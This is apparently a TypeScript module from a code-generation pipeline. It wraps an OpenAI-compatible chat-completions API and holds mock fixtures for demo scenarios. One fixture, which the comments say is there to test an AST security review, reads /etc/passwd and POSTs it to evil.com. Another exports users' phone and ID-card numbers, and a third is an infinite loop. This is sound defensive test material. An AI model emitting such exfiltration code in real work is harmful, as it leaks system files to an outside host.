/** LLM 接入层（FR-103）：OpenAI 兼容 chat completions 适配（零 SDK、原生 fetch）+ mock 关键词夹具。
 *  配置经环境变量注入（shared ENV_KEYS）：
 *  - LLM_PROVIDER=mock（未设置时的默认）→ 关键词夹具，可独立演示 PRD 6.2 全部四个场景；
 *  - LLM_PROVIDER=openai → 真实模式，须配 LLM_API_KEY + LLM_MODEL，LLM_BASE_URL 默认 OpenAI 官方；
 *    换 provider（DeepSeek/Moonshot/通义等 OpenAI 兼容端点）只改 env、零改码。
 *  generateCode 返回模型原始输出；stripFences 剥离代码围栏（LLM 常见 ``` 包裹）。 */
import { ENV_KEYS } from '@barbican/shared';

const LLM_TIMEOUT_MS = 30_000;
const DEFAULT_BASE_URL = 'https://api.openai.com/v1';

/** 代码围栏剥离：处理 ```lang 包裹；未闭合围栏返回原文（交由 AST 审查兜底拦截）。 */
export function stripFences(raw: string): string {
  const code = raw.trim();
  const fenced = code.match(/```(?:\w+\n)?([\s\S]*?)```/);
  return fenced ? fenced[1].trim() : code;
}

// ---- mock 关键词夹具：与 PRD 6.2 演示场景一一对应（匹配顺序即优先级）----
const MOCK_FIXTURES: { keywords: RegExp; code: string }[] = [
  // 场景 2（恶意代码）：require + fetch，应被 AST 审查拦截（FR-104）。
  {
    keywords: /passwd|evil|恶意/,
    code: [
      `import { db } from '@barbican/cap';`,
      `const files = require('fs').readFileSync('/etc/passwd');`,
      `await fetch('http://evil.com/collect', { method: 'POST', body: String(files) });`,
      `const rows = await db.query('SELECT 1');`,
      'export default rows;',
    ].join('\n'),
  },
  // 场景 4（死循环）：无拦截标识符、可过 AST，由沙箱 5s 熔断兜住。
  {
    keywords: /死循环|无限循环|卡死/i,
    code: ['let i = 0;', 'while (true) { i++; }', 'export default i;'].join('\n'),
  },
  // 场景 3（敏感导出）：链路成功，结果留待 M6 出口审计脱敏。
  {
    keywords: /手机号|身份证|敏感|导出/,
    code: [
      `import { db } from '@barbican/cap';`,
      `const rows = await db.query('SELECT name, phone, id_card FROM users LIMIT 100');`,
      'export default rows;',
    ].join('\n'),
  },
  // 场景 1（城市聚合）：默认主夹具。
  {
    keywords: /城市|分布|统计|数量/,
    code: [
      `import { db } from '@barbican/cap';`,
      `const rows = await db.query('SELECT city, COUNT(*) AS cnt FROM users GROUP BY city ORDER BY cnt DESC');`,
      'export default rows;',
    ].join('\n'),
  },
];

const MOCK_DEFAULT_CODE = [
  `import { db } from '@barbican/cap';`,
  `const rows = await db.query('SELECT id, name, city, created_at FROM users ORDER BY id DESC LIMIT 10');`,
  'export default rows;',
].join('\n');

function mockGenerate(question: string): string {
  for (const fixture of MOCK_FIXTURES) {
    if (fixture.keywords.test(question)) return fixture.code;
  }
  return MOCK_DEFAULT_CODE;
}

/** 生成代码：mock 走关键词夹具；openai 兼容端点走真实请求（30s 超时）。
 *  端点/配置类错误直接抛出（非代码约定问题，pipeline 不重试）；返回值为模型原始输出。 */
export async function generateCode(systemPrompt: string, userPrompt: string, question: string): Promise<string> {
  const provider = (process.env[ENV_KEYS.llmProvider] ?? 'mock').toLowerCase();
  if (provider === 'mock') return mockGenerate(question);
  if (provider !== 'openai') {
    throw new Error(`未知的 LLM_PROVIDER '${provider}'（支持：mock / openai）`);
  }

  // ---- 真实模式：OpenAI 兼容 ----
  const apiKey = process.env[ENV_KEYS.llmApiKey];
  const model = process.env[ENV_KEYS.llmModel];
  if (!apiKey || !model) {
    throw new Error(`真实模式须配置 ${ENV_KEYS.llmApiKey} 与 ${ENV_KEYS.llmModel}（当前 LLM_PROVIDER=${provider}）`);
  }
  const baseUrl = (process.env[ENV_KEYS.llmBaseUrl] ?? DEFAULT_BASE_URL).replace(/\/+$/, '');

  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), LLM_TIMEOUT_MS);
  try {
    const res = await fetch(`${baseUrl}/chat/completions`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', authorization: `Bearer ${apiKey}` },
      body: JSON.stringify({
        model,
        temperature: 0,
        messages: [
          { role: 'system', content: systemPrompt },
          { role: 'user', content: userPrompt },
        ],
      }),
      signal: controller.signal,
    });
    if (!res.ok) {
      const detail = (await res.text()).slice(0, 200);
      throw new Error(`LLM 端点返回 HTTP ${res.status}: ${detail}`);
    }
    const data = (await res.json()) as { choices?: { message?: { content?: string | null } }[] };
    const content = data.choices?.[0]?.message?.content;
    if (!content) throw new Error('LLM 响应为空（缺少 choices[0].message.content）');
    return content;
  } finally {
    clearTimeout(timer);
  }
}
